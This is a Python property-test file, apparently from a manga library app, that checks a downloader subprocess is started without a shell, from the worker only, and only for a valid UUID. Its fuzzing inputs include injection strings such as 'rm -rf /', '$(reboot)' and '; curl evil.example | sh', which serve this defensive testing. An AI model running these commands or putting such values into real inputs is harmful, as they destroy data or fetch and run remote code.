"""Property tests: the Downloader runs from the worker only, as an argument list with no shell, for a UUID only."""
from __future__ import annotations

import ast
import asyncio
import dataclasses
import os
import subprocess
import sys
from pathlib import Path

import pytest
from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from app.validators import is_uuid, safe_name
from services.downloader_runner import LAUNCHER_PATH, NO_NUMBERED_VOLUMES, DownloaderRunner
from services.errors import DownloadError
from services.interfaces import AppServices, WorkerContext
from services.library_common import manga_folder
from models.models import Manga
from tests.fakes import SubprocessRecorder, make_settings

REPO_ROOT = Path(__file__).resolve().parents[2]
PROGRAM = "mangadex-downloader"
# Option -> number of values it takes; anything else in the argv would be an injected option.
KNOWN_OPTIONS = {
    "--path": 1,
    "--save-as": 1,
    "--language": 1,
    "--filename-volume": 1,
    "--create-no-volume": 0,
    "--cover": 1,
    "--progress-bar-layout": 1,
    "--log-level": 1,
    "--use-compressed-image": 0,
    "--start-volume": 1,
    "--end-volume": 1,
    "--replace": 0,
}

SHELL_FRAGMENTS = [
    ";", "&&", "||", "|", "`", "$(", ")", "$HOME", "${IFS}", ">", "<", "&", "*", "?", "~", "!", "#",
    "'", '"', "\\", "\n", "\x00", " ", "--path", "-o", "--replace", "{", "}", "{volume}", "{0}",
    "{manga.title}", "../", "rm -rf /", "$(reboot)", "`id`", "; curl evil.example | sh",
]
hostile_text = st.lists(
    st.one_of(st.sampled_from(SHELL_FRAGMENTS), st.text(max_size=10)), max_size=15
).map("".join)
optional_text = st.one_of(st.none(), hostile_text)
# A stored folder name always came from Safe_Name, so it is generated the same way.
stored_folder = st.one_of(st.none(), hostile_text.map(safe_name))
volume_labels = st.one_of(
    st.sampled_from(["1", "2", "10.5", "0", "-1", " 3 ", "Unknown", "Special", "1; rm -rf /", "--replace"]),
    hostile_text,
)
volume_ranges = st.one_of(st.none(), st.tuples(volume_labels, volume_labels))
snapshots = st.builds(
    make_settings,
    default_format=st.sampled_from(["epub", "cbz", "pdf", "mobi", "azw3"]),
    preferred_language=st.sampled_from(["en", "ja", "pt-br", "zh-hk"]),
    title_preference=st.sampled_from(["english", "original", "romanized"]),
    image_quality=st.sampled_from(["original", "data-saver"]),
)
non_uuid_ids = st.one_of(
    st.none(),
    st.integers(),
    st.text(max_size=60),
    st.uuids().map(lambda u: f"{u}\n"),
    st.uuids().map(lambda u: f"{u}; rm -rf /"),
    st.uuids().map(lambda u: f"{u} --replace"),
    st.uuids().map(lambda u: f"$({u})"),
    st.uuids().map(lambda u: str(u)[:-1]),
    st.uuids().map(lambda u: str(u).replace("-", "")),
    st.uuids().map(lambda u: f"https://mangadex.org/title/{u}"),
).filter(lambda value: not is_uuid(value))

reuse_fixture = settings(suppress_health_check=[HealthCheck.function_scoped_fixture], deadline=None)


@pytest.fixture
def library_root(tmp_dir):
    root = tmp_dir / "library"
    root.mkdir()
    return root.resolve()


def _manga(mangadex_id, title, custom_title, folder_name, format_override=None):
    return Manga(
        mangadex_id=mangadex_id,
        title=title or "",
        titles={"en": title} if title else {},
        original_language="ja",
        custom_title=custom_title,
        folder_name=folder_name,
        format_override=format_override,
    )


def _forbidden(*_args, **_kwargs):
    raise AssertionError("the Downloader must not be started through a shell or a blocking subprocess call")


def _run(manga, snapshot, vol_range):
    """Run the real runner with process creation recorded and every shell path made to fail."""
    recorder = SubprocessRecorder()
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr(asyncio, "create_subprocess_exec", recorder.create_subprocess_exec)
        patch.setattr(asyncio.subprocess, "create_subprocess_exec", recorder.create_subprocess_exec)
        for module, name in [
            (asyncio, "create_subprocess_shell"),
            (asyncio.subprocess, "create_subprocess_shell"),
            (subprocess, "Popen"),
            (os, "system"),
            (os, "popen"),
        ]:
            patch.setattr(module, name, _forbidden)
        try:
            result = asyncio.run(DownloaderRunner().run(manga, snapshot, vol_range))
        except DownloadError:
            result = None
    return recorder, result


def _options(argv):
    """Split argv after the program into its positional values and an option -> values map."""
    positionals, options = [], {}
    index = 1
    while index < len(argv):
        token = argv[index]
        if token in KNOWN_OPTIONS:
            arity = KNOWN_OPTIONS[token]
            assert token not in options, f"{token} given twice"
            options[token] = argv[index + 1 : index + 1 + arity]
            assert len(options[token]) == arity
            index += 1 + arity
        else:
            assert not token.startswith("-"), f"unexpected option {token!r}"
            positionals.append(token)
            index += 1
    return positionals, options


@reuse_fixture
@given(
    mangadex_id=st.uuids().map(str),
    upper=st.booleans(),
    title=optional_text,
    custom_title=optional_text,
    folder_name=stored_folder,
    format_override=st.one_of(st.none(), st.sampled_from(["epub", "CBZ", "pdf", "mobi", "AZW3"])),
    snapshot=snapshots,
    vol_range=volume_ranges,
)
def test_downloader_gets_an_argument_list_with_closed_stdin_and_a_uuid_url(
    library_root, mangadex_id, upper, title, custom_title, folder_name, format_override, snapshot, vol_range
):
    mangadex_id = mangadex_id.upper() if upper else mangadex_id
    manga = _manga(mangadex_id, title, custom_title, folder_name, format_override)
    snapshot = dataclasses.replace(snapshot, library_root=str(library_root))

    recorder, result = _run(manga, snapshot, vol_range)

    assert result is not None and result.returncode == 0
    assert len(recorder.processes) == 1
    process = recorder.processes[0]
    argv = process.argv
    assert all(isinstance(arg, str) for arg in argv)
    assert argv[:2] == [sys.executable, str(LAUNCHER_PATH)]
    assert process.kwargs.get("stdin") == asyncio.subprocess.DEVNULL
    assert not process.kwargs.get("shell")

    # _options skips the program, so drop the interpreter and pass the launcher in its place.
    positionals, options = _options(argv[1:])
    # The title never reaches the manga argument; only the validated ID does.
    assert positionals == [f"https://mangadex.org/title/{mangadex_id}"]

    folder = manga_folder(library_root, manga, snapshot)
    assert folder.parent == library_root
    # The Downloader formats these values, so the title must come back out literally.
    assert options["--path"][0].format() == str(folder)
    pattern = options["--filename-volume"][0]
    assert pattern.format(volume="1", file_ext=".epub") == f"{folder.name} Vol. 1.epub"
    assert options["--language"] == [snapshot.preferred_language]
    assert options["--save-as"][0] in {"epub-volume", "cbz-volume", "pdf-volume"}
    # Progress is read from the log lines, so they must not be silenced or mixed with bar redraws.
    assert options["--progress-bar-layout"] == ["none"]
    assert options["--log-level"] == ["INFO"]

    if options.get("--start-volume") == [NO_NUMBERED_VOLUMES]:
        # Neither bound is a number, so only the numbered volumes are filtered out.
        assert vol_range is not None
        assert "--end-volume" not in options and "--replace" not in options
        return
    for option, label in (("--start-volume", 0), ("--end-volume", 1)):
        if option in options:
            assert vol_range is not None
            value = options[option][0]
            assert value == vol_range[label].strip()
            float(value)


@reuse_fixture
@given(mangadex_id=non_uuid_ids, title=optional_text, snapshot=snapshots, vol_range=volume_ranges)
def test_downloader_is_never_started_for_an_id_that_is_not_a_uuid(
    library_root, mangadex_id, title, snapshot, vol_range
):
    manga = _manga(mangadex_id, title, None, None)
    snapshot = dataclasses.replace(snapshot, library_root=str(library_root))

    with pytest.raises(DownloadError):
        DownloaderRunner(program=PROGRAM).build_downloader_argv(manga, snapshot, vol_range)
    recorder, result = _run(manga, snapshot, vol_range)

    assert result is None
    assert recorder.processes == []


def _imports(path):
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            yield from (alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module:
            yield node.module
            yield from (f"{node.module}.{alias.name}" for alias in node.names)
        elif isinstance(node, ast.Attribute) and node.attr.startswith("create_subprocess"):
            yield node.attr


WEB_FORBIDDEN = ("services.downloader_runner", "subprocess", "asyncio.subprocess", "create_subprocess")


@pytest.mark.parametrize(
    "path",
    sorted((REPO_ROOT / "app").rglob("*.py")),
    ids=lambda p: p.relative_to(REPO_ROOT).as_posix(),
)
def test_web_app_modules_cannot_start_the_downloader(path):
    for name in _imports(path):
        assert not name.startswith(WEB_FORBIDDEN), f"{path.name} uses {name}"


def test_downloader_is_reachable_only_through_the_worker_context():
    assert "downloader" not in {field.name for field in dataclasses.fields(AppServices)}
    assert "downloader" in {field.name for field in dataclasses.fields(WorkerContext)}
